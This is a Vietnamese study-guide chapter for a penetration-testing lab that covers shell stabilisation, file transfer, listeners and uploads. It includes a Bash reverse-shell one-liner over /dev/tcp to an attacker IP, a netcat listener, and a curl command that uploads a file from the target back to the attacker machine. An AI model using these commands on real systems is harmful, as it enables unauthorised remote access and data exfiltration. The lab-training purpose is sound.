# 04 · Shell & file — xác nhận môi trường và đường kết nối

[Mục lục](../README.md) · [Quy ước](../README.md#quy-ước)

**Trước khi đổi payload:** máy đích là Linux hay Windows; lệnh được xử lý bởi Bash, sh, CMD hay PowerShell; architecture nào; công cụ nào thực sự tồn tại; IP callback nào đi tới được?

**Reverse shell:** đích kết nối về listener. **Bind shell:** máy học viên kết nối tới cổng trên đích. Có tunnel đi vào được không đảm bảo chiều callback đã đi đúng đường.

## Shell Linux · nâng mức tương tác

Chỉ dùng khi đã có shell Linux và Python 3 tồn tại:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

Ở terminal listener trên Kali: nhấn **Ctrl+Z**, rồi:

```bash
stty raw -echo
fg
```

Trở lại shell đích, nhấn Enter nếu cần và chạy `reset`. Khi kết thúc, khôi phục terminal Kali bằng `stty sane` nếu cần.

PTY giúp tương tác; không thay đổi quyền. `rlwrap` hỗ trợ nhập/chỉnh dòng nhưng không thay thế đầy đủ PTY.

## Chuyển file · ưu tiên đường đi đơn giản và kiểm tra hash

Kali — chỉ phục vụ thư mục chứa file lab cần chuyển:

```bash
cd /path/to/lab-transfer
KALI_IP='192.0.2.20'
python3 -m http.server 8000 --bind "$KALI_IP"
```

Linux đích:

```bash
curl -f -o /tmp/lab-file "http://$KALI_IP:8000/lab-file"
sha256sum /tmp/lab-file
```

Windows PowerShell:

```powershell
Invoke-WebRequest -Uri 'http://192.0.2.20:8000/lab-file' -OutFile '.\lab-file'
Get-FileHash -Algorithm SHA256 '.\lab-file'
```

Có SSH: `scp ./lab-file LAB_USER@TARGET:/tmp/lab-file`. Base64 dùng cho file nhỏ khi cần; đó là encoding, không phải mã hóa. Hash khớp mới xác nhận file toàn vẹn; tải thành công chưa chứng minh file chạy được.

## Listener, môi trường và encoding

```bash
# Kali: kiểm tra IP VPN và mở listener trước
ip -br addr
ip route
rlwrap nc -lvnp 4444

# Linux đích: kiểm tra shell/process và interpreter thực sự có
ps -p $ -o args=
command -v bash sh python3 nc curl wget
uname -m
```

`$SHELL` thường là login shell được cấu hình, không luôn là interpreter đang thực thi. Với Windows: `echo %COMSPEC%` trong CMD; `$PSVersionTable` trong PowerShell; xác định thêm 32/64-bit process.

Sau khi đã có command execution được phép, ví dụ Bash reverse shell trong lab:

```bash
KALI_IP='192.0.2.20'
LPORT='4444'
bash -c "bash -i >& /dev/tcp/$KALI_IP/$LPORT 0>&1"
```

Cần Bash và route callback phù hợp; cú pháp này không mặc định chạy dưới `/bin/sh`. `nc -e` không có trên mọi bản Netcat. Quote/URL encoding/Base64 chỉ giải quyết lớp truyền dữ liệu; không sửa sai OS, interpreter hay network path.

PowerShell `-EncodedCommand` dùng chuỗi Base64 của UTF-16LE. Không nhầm với Base64 UTF-8 thông thường hoặc coi Base64 là encryption.

## SCP và upload trở lại máy học viên

```bash
# Kali → đích
scp ./lab-file student@192.0.2.10:/tmp/lab-file

# Kali kéo đúng artifact được phép
scp student@192.0.2.10:/tmp/lab-result.txt ./lab-result.txt
```

Nếu lab cần HTTP upload và đã cài module `uploadserver`, chỉ phục vụ thư mục riêng:

```bash
# Kali
python3 -m uploadserver 8001 --bind 192.0.2.20

# Linux đích
curl -f -F 'files=@/tmp/lab-result.txt' http://192.0.2.20:8001/upload
```

`python3 -m http.server` thông thường không hỗ trợ POST upload. Không chạy HTTP server từ thư mục chứa credential/key của máy học viên. Kiểm tra protocol, port, bind address và hash ở cả hai phía.

Nguồn nền: [Shell and File transfers](https://app.notion.com/p/38dfc7553bcc8046b02fd45c9158d84a) và Flow · ToolBox.

---

[← 03 · Initial access](03-initial-access.md) · [05 · Linux privilege escalation →](05-linux-privesc.md)
